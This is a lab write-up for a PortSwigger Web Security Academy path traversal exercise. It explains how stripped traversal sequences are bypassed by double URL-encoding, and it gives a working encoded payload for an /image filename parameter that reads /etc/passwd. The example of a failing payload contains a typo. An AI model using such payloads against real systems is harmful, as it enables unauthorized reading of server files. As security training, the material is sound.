---
title: "Path Traversal Bypass via Double URL Decoding | PortSwigger"
description: >-
  Path Traversal Bypass via Double URL Decoding notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Path Traversal Bypass via Double URL Decoding

### File Path Traversal, Traversal Sequences Stripped with Superfluous URL-decode

{% embed URL="https://portswigger.net/web-security/file-path-traversal/lab-superfluous-URL-decode" %}

This lab presents a vulnerability of  path traversal  when displaying the images produced. /
The application blocks the crossover sequences in the filename provided by the user, then applies an additional URL decoding before using this value.

The objective is to read the contents of the `/etc/passwd` file.

The following standard load is found not to work:

```bash
../../../../../etc/paswd
```

To bypass this filter, a technique consists of **encode URL twice** and send it in the `filename` parameter of the `/image` endpoint:

{% code overflow="wrap" %}
```bash
/image?filename=%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%36%35%25%37%34%25%36%33%25%32%66%25%37%30%25%36%31%25%37%33%25%37%33%25%37%37%25%36%34
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (253).png" alt=""><figcaption></figcaption></figure>
